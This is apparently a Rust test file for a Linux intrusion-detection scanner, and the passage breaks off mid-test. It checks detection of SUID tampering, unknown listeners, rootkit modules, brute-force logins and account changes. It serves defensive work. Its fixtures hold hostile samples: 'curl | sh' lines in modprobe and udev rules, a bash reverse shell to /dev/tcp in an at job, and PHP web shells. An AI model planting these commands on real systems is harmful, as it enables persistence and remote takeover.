    let clean = run_scan(&sys, &Config::default(), &o, &|_| {});
    assert_eq!(
        clean.summary.critical + clean.summary.high,
        0,
        "{:?}",
        clean.findings.iter().map(|f| (&f.rule, f.severity)).collect::<Vec<_>>()
    );
    assert!(refresh_upgraded(&clean, &base).expect("refresh") >= 2);
    suid(&root, "/usr/bin/su", "su with a backdoor");
    let again = run_scan(&sys, &Config::default(), &o, &|_| {});
    assert!(again.upgraded_files.is_empty(), "{:?}", again.upgraded_files);
    assert!(
        again.findings.iter().any(|f| f.rule == "BASE-SUID-CHANGED" && f.evidence.contains("/usr/bin/su")),
        "tampering stays"
    );
}

#[test]
fn many_ports_of_one_program_become_one_finding() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    let hdr = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n";
    let line = |i: u32, port: u16, inode: u32| {
        format!("   {i}: 00000000:{port:04X} 00000000:0000 0A 00000000:00000000 00:00000000 00000000   113        0 {inode} 1 0 100 0 0 10 0\n")
    };
    write(
        root,
        "/proc/net/tcp",
        &format!("{hdr}{}{}{}", line(0, 53489, 701), line(1, 53711, 702), line(2, 40000, 703)),
    );
    write(root, "/proc/1965/stat", "1965 (rpc.statd) S 1 0 0 0 -1 4194560 0 0 0 0 0 0 0 0 20 0 1 0 100\n");
    write(root, "/proc/1965/status", "Name:\trpc.statd\nTgid:\t1965\nPPid:\t1\nUid:\t113\t113\t113\t113\n");
    write(root, "/proc/1965/cmdline", "/usr/sbin/rpc.statd\0");
    symlink("/usr/sbin/rpc.statd", root.join("proc/1965/exe")).expect("exe");
    fs::create_dir_all(root.join("proc/1965/fd")).expect("fd");
    for (n, inode) in [(5, 701), (6, 702), (7, 703)] {
        symlink(format!("socket:[{inode}]"), root.join(format!("proc/1965/fd/{n}"))).expect("sock");
    }
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts(&[ModuleId::NetProc]), &|_| {});
    let f: Vec<_> = report.findings.iter().filter(|f| f.rule == "NET-LISTEN-UNKNOWN").collect();
    assert_eq!(f.len(), 1, "{f:?}");
    assert!(
        f[0].title.contains("tcp/40000") && f[0].title.contains("tcp/53711") && f[0].title.contains("(rpc.statd)"),
        "{}",
        f[0].title
    );
    assert!(f[0].description.contains("NFS"), "{}", f[0].description);
    assert_eq!(f[0].evidence.matches("socket:").count(), 3);
}

#[test]
fn random_ports_of_a_known_program_are_not_new_listeners() {
    use scanner::baseline::ListenerKey;
    use scanner::modules::net_proc::Connection;
    let key = |proto: &str, port: u16, process: &str| ListenerKey {
        proto: proto.into(),
        port,
        process: process.into(),
        exe: String::new(),
        reach: String::new(),
    };
    let conn = |proto: &str, port: u16, process: &str| Connection {
        proto: proto.into(),
        local_addr: "0.0.0.0".into(),
        local_port: port,
        remote_addr: "0.0.0.0".into(),
        remote_port: 0,
        state: "UNCONN".into(),
        listening: true,
        uid: 1000,
        inode: 1,
        pid: Some(1),
        process: Some(process.into()),
        cmdline: None,
        exe: None,
    };
    let base = Baseline {
        format_version: 1,
        created_at: "then".into(),
        hostname: "h".into(),
        kernel: "k".into(),
        os: "o".into(),
        scanner_version: "0".into(),
        modules: vec!["net_proc".into()],
        suid: vec![],
        listeners: vec![key("udp", 1716, "kdeconnectd"), key("udp", 40000, "kdeconnectd")],
        persistence_files: Default::default(),
        held_back: Default::default(),
        accounts: vec![],
        boot: Default::default(),
        desktop: None,
        ssh_keys: None,
        bluetooth: None,
        peripherals: None,
        addons: None,
        editor_plugins: None,
        local_packages: None,
        firewall_rules: None,
        installed_packages: None,
        package_sums: None,
        home_programs: None,
        capabilities: None,
        enabled_units: None,
        local_programs: None,
        shell_addons: None,
    };
    let mut inv = scanner::modules::Inventory::default();
    for p in [35622, 37707, 45314] {
        inv.connections.push(conn("udp", p, "kdeconnectd"));
    }
    let (f, _) = baseline::compare(&base, &inv, &["net_proc".to_string()]);
    assert!(f.is_empty(), "random ports of a known program: {f:?}");
    // a fixed low port, or a program that was not there before, is still reported, one finding per program
    inv.connections.push(conn("tcp", 4444, "mystery"));
    inv.connections.push(conn("tcp", 50000, "mystery"));
    let (f, _) = baseline::compare(&base, &inv, &["net_proc".to_string()]);
    assert_eq!(f.len(), 1);
    assert_eq!(f[0].severity, Severity::High);
    assert!(f[0].title.contains("tcp/4444") && f[0].title.contains("tcp/50000"), "{}", f[0].title);
}

#[test]
fn an_incomplete_baseline_is_completed_after_a_clean_root_scan() {
    use scanner::autobaseline::{auto_save_to, AutoBaseline};
    use scanner::report::Report;
    let dir = tempfile::tempdir().expect("tempdir");
    let path = dir.path().join("baseline.json");
    let mut quick = Report {
        running_as_root: true,
        scan_root: "/".into(),
        modules: vec!["net_proc".into(), "persistence".into()],
        ..Report::default()
    };
    quick.finalize();
    Baseline::from_report(&quick).save(&path).expect("save");
    let mut full = Report {
        running_as_root: true,
        scan_root: "/".into(),
        modules: ModuleId::CORE.iter().map(|m| m.id().to_string()).collect(),
        ..Report::default()
    };
    full.finalize();
    match auto_save_to(&full, &path) {
        AutoBaseline::Completed(_, parts) => {
            assert_eq!(parts, vec!["proc_audit".to_string(), "fs_perms".to_string(), "desktop_session".to_string()])
        }
        other => panic!("{other:?}"),
    }
    assert!(Baseline::load(&path).expect("load").modules.iter().any(|m| m == "fs_perms"));
    assert_eq!(auto_save_to(&full, &path), AutoBaseline::NotNeeded, "complete now");
}

#[test]
fn several_updated_programs_become_one_restart_finding() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    for (pid, exe) in
        [(300u32, "/usr/libexec/flatpak-session-helper"), (301, "/usr/bin/firefox-esr"), (302, "/home/x/payload")]
    {
        write(
            root,
            &format!("/proc/{pid}/stat"),
            &format!("{pid} (x) S 1 0 0 0 -1 4194560 0 0 0 0 0 0 0 0 20 0 1 0 100\n"),
        );
        write(
            root,
            &format!("/proc/{pid}/status"),
            &format!("Name:\tx\nTgid:\t{pid}\nPPid:\t1\nUid:\t1000\t1000\t1000\t1000\n"),
        );
        write(root, &format!("/proc/{pid}/cmdline"), &format!("{exe}\0"));
        symlink(format!("{exe} (deleted)"), root.join(format!("proc/{pid}/exe"))).expect("exe");
    }
    // the two system programs were replaced by a package upgrade: the new files are there, and
    // packages own them (a deleted program with nothing in its place and no package is High)
    let mut list = String::new();
    let mut sums = String::new();
    for exe in ["/usr/libexec/flatpak-session-helper", "/usr/bin/firefox-esr"] {
        write(root, exe, "new version");
        list.push_str(&format!("{exe}\n"));
        sums.push_str(&format!("{}  {}\n", md5_of("new version"), exe.trim_start_matches('/')));
    }
    write(root, "/var/lib/dpkg/status", "Package: upgraded\nStatus: install ok installed\n");
    write(root, "/var/lib/dpkg/info/upgraded.list", &list);
    write(root, "/var/lib/dpkg/info/upgraded.md5sums", &sums);
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts(&[ModuleId::ProcAudit]), &|_| {});
    let deleted: Vec<_> = report.findings.iter().filter(|f| f.rule == "PROC-DELETED").collect();
    assert_eq!(deleted.len(), 2, "{deleted:?}");
    let grouped = deleted.iter().find(|f| f.title.contains("need a restart")).expect("grouped");
    assert!(
        grouped.title.contains("flatpak-session-helper") && grouped.title.contains("firefox-esr"),
        "{}",
        grouped.title
    );
    assert!(deleted.iter().any(|f| f.title.contains("/home/x/payload")));
}

#[test]
fn library_path_in_tmp_is_flagged_but_normal_ones_are_not() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/ld.so.conf", "include /etc/ld.so.conf.d/*.conf\n");
    write(
        root,
        "/etc/ld.so.conf.d/x86_64-linux-gnu.conf",
        "# Multiarch\n/usr/local/lib/x86_64-linux-gnu\n/lib/x86_64-linux-gnu\n",
    );
    write(root, "/etc/ld.so.conf.d/zz.conf", "/dev/shm/.lib\n");
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts(&[ModuleId::Persistence]), &|_| {});
    let f: Vec<_> = report.findings.iter().filter(|f| f.rule == "PERS-LDCONF").collect();
    assert_eq!(f.len(), 1, "{f:?}");
    assert_eq!(f[0].severity, Severity::High);
    assert!(f[0].evidence.contains("zz.conf:1: /dev/shm/.lib"));
}

#[test]
fn files_an_older_version_did_not_track_are_not_high_and_get_added() {
    use scanner::autobaseline::{auto_save_to, AutoBaseline};
    use scanner::report::Report;
    let dir = tempfile::tempdir().expect("tempdir");
    let path = dir.path().join("baseline.json");
    let core: Vec<String> = ModuleId::CORE.iter().map(|m| m.id().to_string()).collect();
    let mut old = Report {
        running_as_root: true,
        scan_root: "/".into(),
        version: "0.2.0".into(),
        modules: core.clone(),
        ..Report::default()
    };
    old.finalize();
    Baseline::from_report(&old).save(&path).expect("save");

    let mut inv = scanner::modules::Inventory::default();
    inv.persistence_files.insert("/etc/ld.so.conf".into(), "abc".into());
    let mut base = Baseline::load(&path).expect("load");
    base.scanner_version = "0.2.0".into();
    let (f, _) = baseline::compare(&base, &inv, &core);
    assert_eq!(f.len(), 1);
    assert_eq!(f[0].severity, Severity::Low, "new to the baseline, not suspicious");

    let mut now =
        Report { running_as_root: true, scan_root: "/".into(), modules: core, inventory: inv, ..Report::default() };
    now.finalize();
    base.save(&path).expect("save");
    assert!(matches!(auto_save_to(&now, &path), AutoBaseline::Completed(..)));
    let after = Baseline::load(&path).expect("load");
    assert!(after.persistence_files.contains_key("/etc/ld.so.conf"));
    assert_eq!(after.scanner_version, env!("CARGO_PKG_VERSION"));
}

#[test]
fn libvirt_dnsmasq_is_not_an_unknown_listener() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    let hdr = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n";
    write(root, "/proc/net/udp", &format!("{hdr}   0: 00000000:0043 00000000:0000 07 00000000:00000000 00:00000000 00000000 65534        0 800 1 0 100 0 0 10 0\n"));
    write(root, "/proc/1621/stat", "1621 (dnsmasq) S 1 0 0 0 -1 4194560 0 0 0 0 0 0 0 0 20 0 1 0 100\n");
    write(root, "/proc/1621/status", "Name:\tdnsmasq\nTgid:\t1621\nPPid:\t1\nUid:\t65534\t65534\t65534\t65534\n");
    write(root, "/proc/1621/cmdline", "/usr/sbin/dnsmasq\0--conf-file=/var/lib/libvirt/dnsmasq/default.conf\0");
    symlink("/usr/sbin/dnsmasq", root.join("proc/1621/exe")).expect("exe");
    fs::create_dir_all(root.join("proc/1621/fd")).expect("fd");
    symlink("socket:[800]", root.join("proc/1621/fd/4")).expect("sock");
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts(&[ModuleId::NetProc]), &|_| {});
    assert!(!report.has_rule("NET-LISTEN-UNKNOWN"), "{:?}", report.findings);
}

#[test]
fn lynis_suggestions_are_listed_and_many_debsums_docs_are_grouped() {
    let f = parse_lynis(
        "",
        "suggestion[]=AUTH-9286|Configure minimum password age|\nsuggestion[]=BOOT-5264|Harden the boot service|\n",
    );
    assert!(f[0].evidence.contains("AUTH-9286: Configure minimum password age"), "{}", f[0].evidence);
    let g = parse_debsums("/usr/share/doc/a/x\n/usr/share/doc/b/y\n/usr/share/doc/c/z\n/usr/bin/ls\n", "");
    assert_eq!(g.len(), 2, "one program finding + one grouped finding");
    assert!(g.iter().any(|x| x.severity == Severity::Critical && x.title.contains("/usr/bin/ls")));
    assert!(g.iter().any(|x| x.title.contains("3 documentation/data files")));
    assert_eq!(parse_debsums("/usr/share/doc/a/x\n", "").len(), 1, "a single file stays as it is");
}

#[test]
fn an_old_whitelist_gets_new_defaults_but_keeps_the_persons_changes() {
    use scanner::config_update::{update_file, Update};
    let dir = tempfile::tempdir().expect("tempdir");
    let path = dir.path().join("whitelist.toml");
    // as written by an older version: no browsers, a user's own entry and a comment
    fs::write(
        &path,
        "# my own comment\nallowed_listen_processes = [\n    \"avahi-daemon\",\n    \"my-own-service\",\n]\nallowed_listen_ports = [\"tcp/22\", \"tcp/8123\"]\nreport_loopback_listeners = true\n",
    )
    .expect("write");

    // loading already applies the new defaults, without touching the file
    let loaded = Config::load(&path).expect("load");
    assert!(loaded.allowed_listen_processes.iter().any(|p| p == "firefox-esr"));
    assert!(fs::read_to_string(&path).expect("read").starts_with("# my own comment"));
    assert!(!fs::read_to_string(&path).expect("read").contains("firefox-esr"));

    // updating writes them, keeps the comment, own entries and settings, and saves a backup
    let Update::Added { entries, backup } = update_file(&path).expect("update") else { panic!("expected additions") };
    assert!(entries.iter().any(|e| e == "allowed_listen_processes: firefox-esr"), "{entries:?}");
    assert!(backup.exists());
    let text = fs::read_to_string(&path).expect("read");
    assert!(
        text.contains("# my own comment") && text.contains("my-own-service") && text.contains("tcp/8123"),
        "{text}"
    );
    let cfg = Config::load(&path).expect("load");
    assert!(cfg.report_loopback_listeners, "own settings kept");
    assert!(cfg.allowed_listen_processes.iter().any(|p| p == "firefox-esr"));
    assert!(cfg.allowed_pam_modules.iter().any(|p| p == "pam_wtmpdb"), "missing lists are added");
    assert_eq!(update_file(&path).expect("again"), Update::UpToDate);

    // an entry the user removes stays removed
    let without = fs::read_to_string(&path).expect("read").replace("\"firefox-esr\",", "");
    fs::write(&path, without).expect("write");
    assert_eq!(update_file(&path).expect("update"), Update::UpToDate);
    assert!(!Config::load(&path).expect("load").allowed_listen_processes.iter().any(|p| p == "firefox-esr"));
}

#[test]
fn whitelist_updates_can_be_switched_off_and_a_missing_file_is_created() {
    use scanner::config_update::{update_file, Update};
    let dir = tempfile::tempdir().expect("tempdir");
    let off = dir.path().join("off.toml");
    fs::write(&off, "add_new_defaults = false\nallowed_listen_ports = [\"tcp/22\"]\n").expect("write");
    assert_eq!(update_file(&off).expect("update"), Update::SwitchedOff);
    assert_eq!(Config::load(&off).expect("load").allowed_listen_ports, vec!["tcp/22".to_string()]);

    let new = dir.path().join("etc/scanner/whitelist.toml");
    assert_eq!(update_file(&new).expect("create"), Update::Created);
    assert_eq!(Config::load(&new).expect("load"), Config::default());
    assert_eq!(update_file(&new).expect("again"), Update::UpToDate);

    let broken = dir.path().join("broken.toml");
    fs::write(&broken, "allowed_listen_ports = oops").expect("write");
    assert!(update_file(&broken).is_err());
    assert_eq!(
        fs::read_to_string(&broken).expect("read"),
        "allowed_listen_ports = oops",
        "a broken file is never rewritten"
    );
}

#[test]
fn login_lines_are_parsed_and_cannot_be_spoofed_by_user_names() {
    use scanner::modules::auth_logs::{parse_line, Kind};
    let e = parse_line("2026-11-25T10:00:00+0100 laptop sshd-session[12]: Failed password for invalid user oracle from 198.51.100.7 port 5000 ssh2").expect("ssh");
    assert_eq!((e.kind, e.user.as_str(), e.source.as_str()), (Kind::SshFailed, "oracle", "198.51.100.7"));
    let e = parse_line(
        "Nov 25 10:00:01 laptop sshd[13]: Accepted publickey for anna from 192.168.1.5 port 22 ssh2: ED25519 SHA256:x",
    )
    .expect("accepted");
    assert_eq!(e.kind, Kind::SshAccepted { method: "publickey".into() });
    assert_eq!(e.time, "Nov 25 10:00:01");
    // a user name made to look like a success is still an invalid-user attempt from the real address
    let e = parse_line("2026-11-25T10:00:02+0100 h sshd[1]: Invalid user x Accepted password for root from 10.0.0.1 from 198.51.100.9 port 1").expect("spoof");
    assert_eq!(e.kind, Kind::SshInvalidUser);
    assert_eq!(e.source, "198.51.100.9");
    let e = parse_line("2026-11-25T10:00:03+0100 h sudo[2]:     bob : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/ls").expect("wrong password");
    assert_eq!((e.kind, e.user.as_str()), (Kind::SudoWrongPassword { attempts: 3 }, "bob"));
    let e = parse_line(
        "2026-11-25T10:00:04+0100 h sudo:  eve : user NOT in sudoers ; TTY=pts/1 ; USER=root ; COMMAND=/bin/sh",
    )
    .expect("denied");
    assert_eq!(e.kind, Kind::SudoDenied);
    let e = parse_line("2026-11-25T10:00:05+0100 h su[3]: FAILED SU (to root) bob on pts/0").expect("switch user");
    assert_eq!(e.kind, Kind::SuFailed { target: "root".into() });
    let e = parse_line("2026-11-25T10:00:06+0100 h sddm-helper[4]: pam_unix(sddm:auth): authentication failure; logname= uid=0 euid=0 tty= ruser= rhost=  user=anna").expect("desktop");
    assert_eq!((e.kind, e.user.as_str()), (Kind::LocalFailed { service: "sddm".into() }, "anna"));
    // SSH PAM lines are not counted twice, and ordinary lines are ignored
    assert!(
        parse_line("2026-11-25T10:00:07+0100 h sshd[5]: pam_unix(sshd:auth): authentication failure; user=x").is_none()
    );
    assert!(parse_line("2026-11-25T10:00:08+0100 h CRON[6]: pam_unix(cron:session): session opened for user root")
        .is_none());
    assert!(parse_line("garbage").is_none());
}

#[test]
fn login_findings_have_sensible_levels() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    let mut log = String::new();
    for i in 0..3 {
        log.push_str(&format!(
            "2026-11-25T09:00:0{i}+0100 h sshd[1]: Failed password for anna from 192.168.1.20 port 1 ssh2\n"
        ));
    }
    log.push_str("2026-11-25T09:01:00+0100 h sshd[1]: Accepted password for anna from 192.168.1.20 port 1 ssh2\n");
    log.push_str("2026-11-25T09:02:00+0100 h sudo[2]: bob : 1 incorrect password attempt ; TTY=pts/0 ; USER=root ; COMMAND=/bin/ls\n");
    write(root, "/var/log/auth.log", &log);
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts(&[ModuleId::AuthLogs]), &|_| {});
    assert!(!report.has_rule("AUTH-SSH-SUCCESS-AFTER-FAIL"), "three typos then success is normal");
    assert!(!report.has_rule("AUTH-SSH-BRUTEFORCE"));
    let low: Vec<_> =
        report.findings.iter().filter(|f| f.rule == "AUTH-SSH-FAILED" || f.rule == "AUTH-SUDO-FAILED").collect();
    assert_eq!(low.len(), 2, "{:?}", report.findings);
    assert!(low.iter().all(|f| f.severity == Severity::Low));

    // many guesses followed by a success is Critical
    for i in 0..20 {
        log.push_str(&format!(
            "2026-11-25T10:00:{i:02}+0100 h sshd[1]: Failed password for root from 203.0.113.5 port 1 ssh2\n"
        ));
    }
    log.push_str("2026-11-25T10:05:00+0100 h sshd[1]: Accepted password for root from 203.0.113.5 port 1 ssh2\n");
    write(root, "/var/log/auth.log", &log);
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts(&[ModuleId::AuthLogs]), &|_| {});
    assert_eq!(report.findings[0].rule, "AUTH-SSH-SUCCESS-AFTER-FAIL");
    assert_eq!(report.findings[0].severity, Severity::Critical);
    assert!(report.has_rule("AUTH-SSH-BRUTEFORCE") && report.has_rule("AUTH-SSH-ROOT-PASSWORD"));
}

#[test]
fn no_login_log_is_a_note_not_a_crash() {
    let dir = tempfile::tempdir().expect("tempdir");
    let report = run_scan(&SysRoot::new(dir.path()), &Config::default(), &opts(&[ModuleId::AuthLogs]), &|_| {});
    assert!(report.findings.is_empty());
    assert!(report.notes.iter().any(|n| n.contains("no login log")), "{:?}", report.notes);
}

fn rules(report: &scanner::Report) -> Vec<String> {
    report.findings.iter().map(|f| format!("{} {:?} {}", f.rule, f.severity, f.title)).collect()
}

fn found<'a>(report: &'a scanner::Report, rule: &str) -> &'a scanner::Finding {
    report.findings.iter().find(|f| f.rule == rule).unwrap_or_else(|| panic!("no {rule} in {:#?}", rules(report)))
}

#[test]
fn kernel_modules_and_settings() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/proc/modules", "ext4 1000 1 - Live 0x0\nnvidia 100 0 - Live 0x0 (POE)\nevil_driver 10 0 - Live 0x0 (OE)\ndiamorphine 10 0 - Live 0x0 (OE)\n");
    for m in ["ext4", "nvidia", "evil_driver", "diamorphine", "ghost"] {
        write(root, &format!("/sys/module/{m}/initstate"), "live\n");
    }
    write(root, "/sys/module/printk/parameters/x", "1"); // built in: no initstate
    write(root, "/proc/sys/kernel/core_pattern", "|/tmp/.x %p\n");
    write(root, "/proc/sys/kernel/modprobe", "/sbin/modprobe\n");
    write(root, "/proc/sys/kernel/randomize_va_space", "0\n");
    write(root, "/etc/modprobe.d/x.conf", "install dummy /bin/true\ninstall net-pf-10 curl -s http://x/y | sh\n");
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts(&[ModuleId::Kernel]), &|_| {});
    assert!(found(&report, "KERN-MODULE-HIDDEN").title.contains("ghost"));
    assert_eq!(found(&report, "KERN-ROOTKIT-NAME").severity, Severity::Critical);
    let untrusted = found(&report, "KERN-MODULE-UNTRUSTED");
    assert!(
        untrusted.evidence.contains("evil_driver") && !untrusted.evidence.contains("nvidia"),
        "{}",
        untrusted.evidence
    );
    assert!(report
        .findings
        .iter()
        .any(|f| f.rule == "KERN-SYSCTL" && f.title.contains("core_pattern") && f.severity == Severity::Critical));
    assert!(report.findings.iter().any(|f| f.rule == "KERN-SYSCTL" && f.title.contains("randomize_va_space")));
    assert!(!report.findings.iter().any(|f| f.title.contains("kernel.modprobe")), "the default modprobe path is fine");
    assert_eq!(report.findings.iter().filter(|f| f.rule == "KERN-MODPROBE-CMD").count(), 1);
}

#[test]
fn network_extras_dns_hosts_arp_routes_and_outbound() {
    use scanner::modules::netwatch::is_public;
    assert!(
        is_public(&"203.0.113.9".parse().expect("ip"))
            && !is_public(&"192.168.1.1".parse().expect("ip"))
            && !is_public(&"100.111.1.1".parse().expect("ip"))
    );
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    let hdr = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n";
    let line = |i: u32, remote: &str, inode: u32| {
        let r: SocketAddr = remote.parse().expect("addr");
        format!(
            "   {i}: {} {} 01 00000000:00000000 00:00000000 00000000     0        0 {inode} 1 0 100 0 0 10 0\n",
            encode_hex_addr(&"10.0.0.2:45000".parse().expect("addr")),
            encode_hex_addr(&r)
        )
    };
    write(
        root,
        "/proc/net/tcp",
        &format!(
            "{hdr}{}{}{}",
            line(0, "93.184.216.34:6881", 901),
            line(1, "93.184.216.34:443", 902),
            line(2, "45.33.1.1:53", 903)
        ),
    );
    write(root, "/proc/700/stat", "700 (agent) S 1 0 0 0 -1 4194560 0 0 0 0 0 0 0 0 20 0 1 0 100\n");
    write(root, "/proc/700/status", "Name:\tagent\nTgid:\t700\nPPid:\t1\nUid:\t0\t0\t0\t0\n");
    write(root, "/proc/700/cmdline", "/opt/agent/agent\0");
    symlink("/opt/agent/agent", root.join("proc/700/exe")).expect("exe");
    fs::create_dir_all(root.join("proc/700/fd")).expect("fd");
    for (n, inode) in [(3, 901), (4, 902), (5, 903)] {
        symlink(format!("socket:[{inode}]"), root.join(format!("proc/700/fd/{n}"))).expect("sock");
    }
    write(root, "/etc/resolv.conf", "nameserver 192.168.1.1\nnameserver 185.1.2.3\n");
    write(root, "/etc/hosts", "127.0.0.1 localhost\n6.6.6.6 deb.debian.org security.debian.org\n");
    write(root, "/proc/net/route", "Iface\tDestination\tGateway\tFlags\tRefCnt\tUse\tMetric\tMask\tMTU\tWindow\tIRTT\neth0\t00000000\t0100000A\t0003\t0\t0\t100\t00000000\t0\t0\t0\n");
    write(root, "/proc/net/arp", "IP address       HW type     Flags       HW address            Mask     Device\n10.0.0.1         0x1         0x2         aa:bb:cc:dd:ee:ff     *        eth0\n10.0.0.66        0x1         0x2         aa:bb:cc:dd:ee:ff     *        eth0\n");
    write(root, "/sys/class/net/eth0/flags", "0x1103\n");
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts(&[ModuleId::NetProc]), &|_| {});
    let out = found(&report, "NET-OUTBOUND-UNUSUAL");
    assert!(out.evidence.contains("6881") && !out.evidence.contains(":443"), "{}", out.evidence);
    found(&report, "NET-DNS-DIRECT");
    assert!(found(&report, "NET-RESOLVER").evidence.contains("185.1.2.3"));
    assert_eq!(found(&report, "NET-HOSTS-OVERRIDE").severity, Severity::High);
    assert_eq!(found(&report, "NET-ARP-DUPLICATE").severity, Severity::High, "gateway MAC reused");
    found(&report, "NET-PROMISC");
    assert!(!report.has_rule("NET-ROUTE-DEFAULT"));
}

#[test]
fn udev_at_jobs_keys_and_account_changes() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path().join("root");
    write(&root, "/etc/passwd", "root:x:0:0::/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\n");
    write(&root, "/etc/group", "root:x:0:\nsudo:x:27:\nwww-data:x:33:\n");
    write(&root, "/etc/shadow", "root:$y$abc:1::\nwww-data:*:1::\n");
    let sys = SysRoot::new(&root);
    let o = opts(&[ModuleId::Persistence]);
    let first = run_scan(&sys, &Config::default(), &o, &|_| {});
    let base = dir.path().join("baseline.json");
    Baseline::from_report(&first).save(&base).expect("save");

    write(&root, "/etc/passwd", "root:x:0:0::/root:/bin/bash\nwww-data:x:33:33::/var/www:/bin/bash\neve:x:1001:1001::/home/eve:/bin/bash\n_apt:x:42:65534::/nonexistent:/usr/sbin/nologin\n");
    write(&root, "/etc/group", "root:x:0:\nsudo:x:27:www-data\nwww-data:x:33:\n");
    write(&root, "/etc/shadow", "root:$y$abc:1::\nwww-data:$y$new:1::\neve:$y$x:1::\n_apt:*:1::\n");
    write(&root, "/etc/udev/rules.d/99-x.rules", "ACTION==\"add\", RUN+=\"/bin/sh -c 'curl http://x/y | sh'\"\n");
    write(
        &root,
        "/var/spool/cron/atjobs/a0001",
        "#!/bin/sh\nexport HOME='/home/x'\ncd /home/x\nbash -i >& /dev/tcp/203.0.113.1/4444 0>&1\n",
    );
    write(&root, "/etc/ssl/private/server.key", "key");
    fs::set_permissions(root.join("etc/ssl/private/server.key"), fs::Permissions::from_mode(0o644)).expect("chmod");
    let report = run_scan(&sys, &Config::default(), &ScanOptions { baseline_compare: Some(base), ..o }, &|_| {});
    let new: Vec<_> = report.findings.iter().filter(|f| f.rule == "BASE-ACCOUNT-NEW").collect();
    assert!(new.iter().any(|f| f.title.contains("eve") && f.severity == Severity::High), "{new:?}");
    assert!(new.iter().any(|f| f.title.contains("_apt") && f.severity == Severity::Low), "{new:?}");
    assert_eq!(found(&report, "BASE-ACCOUNT-SHELL").severity, Severity::Critical);
    assert!(found(&report, "BASE-ACCOUNT-GROUP").evidence.contains("sudo"));
    found(&report, "BASE-ACCOUNT-PASSWORD");
    assert_eq!(found(&report, "PERS-UDEV").severity, Severity::Critical);
    // the at job is judged by the check of cron and at (PERS-CRON-CMD), once
    assert_eq!(found(&report, "PERS-CRON-CMD").severity, Severity::Critical);
    assert_eq!(found(&report, "PERS-KEY-PERMS").severity, Severity::High);
}

#[test]
fn web_shells_and_container_access() {
    use scanner::modules::services::webshell_pattern;
    assert!(webshell_pattern("<?php eval ( $_POST['x'] ); ?>").is_some());
    assert!(webshell_pattern("<?php echo htmlspecialchars($_GET['q']); ?>").is_none());
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/var/www/html/index.php", "<?php echo 'hi'; ?>");
    write(root, "/var/www/html/uploads/.x.php", "<?php system($_REQUEST['c']); ?>");
    write(root, "/var/www/html/notes.txt", "eval($_POST['x'])");
    write(root, "/run/docker.sock", "");
    fs::set_permissions(root.join("run/docker.sock"), fs::Permissions::from_mode(0o666)).expect("chmod");
    write(root, "/proc/900/stat", "900 (sh) S 1 0 0 0 -1 4194560 0 0 0 0 0 0 0 0 20 0 1 0 100\n");
    write(root, "/proc/900/status", "Name:\tsh\nTgid:\t900\nUid:\t0\t0\t0\t0\nCapEff:\t000001ffffffffff\n");
    write(root, "/proc/900/cgroup", "0::/system.slice/docker-abc.scope\n");
    write(root, "/proc/900/mountinfo", "1 2 0:1 /run/docker.sock /var/run/docker.sock rw - tmpfs tmpfs rw\n");
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts(&[ModuleId::Services]), &|_| {});
    assert_eq!(report.findings.iter().filter(|f| f.rule == "SVC-WEBSHELL").count(), 1, "{:#?}", rules(&report));
    assert_eq!(found(&report, "SVC-WEBSHELL").severity, Severity::Critical);
    assert_eq!(found(&report, "SVC-CONTAINER-SOCKET").severity, Severity::Critical);
    found(&report, "SVC-CONTAINER-PRIVILEGED");
    found(&report, "SVC-CONTAINER-SOCKET-MOUNT");
}

#[test]
fn log_and_time_integrity_and_account_events() {
    use scanner::modules::auth_logs::{parse_line, Kind};
    use scanner::modules::integrity::{backward_jumps, utmp_damage};
    assert_eq!(utmp_damage(&[1u8; 384 * 2]), (false, 0));
    assert_eq!(utmp_damage(&[0u8; 384 + 10]), (true, 1));
    assert_eq!(backward_jumps("2026-01-02T10:00:00+01:00 a\n2026-01-02T08:00:00+01:00 b\n").len(), 1);
    assert!(backward_jumps("2026-01-02T10:00:00+01:00 a\n2026-01-02T09:59:00+01:00 b\n").is_empty());
    let e = parse_line("2026-01-02T10:00:00+01:00 h useradd[1]: new user: name=eve, UID=1001, GID=1001, home=/home/eve, shell=/bin/bash, from=none").expect("useradd");
    assert_eq!((e.kind, e.user.as_str()), (Kind::Created { what: "user" }, "eve"));
    let e = parse_line("2026-01-02T10:00:01+01:00 h usermod[2]: add 'eve' to group 'sudo'").expect("usermod");
    assert_eq!(e.kind, Kind::GroupAdded { group: "sudo".into() });
    let e =
        parse_line("2026-01-02T10:00:02+01:00 h gpasswd[3]: user eve added by root to group docker").expect("gpasswd");
    assert_eq!(e.kind, Kind::GroupAdded { group: "docker".into() });

    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    fs::create_dir_all(root.join("home/eve")).expect("mkdir");
    symlink("/dev/null", root.join("home/eve/.bash_history")).expect("link");
    write(
        root,
        "/var/log/auth.log",
        "2026-01-02T10:00:00+01:00 h usermod[2]: add 'eve' to group 'sudo'\n2026-01-02T06:00:00+01:00 h CRON[1]: x\n",
    );
    fs::write(root.join("var/log/wtmp"), [0u8; 100]).expect("wtmp");
    let report =
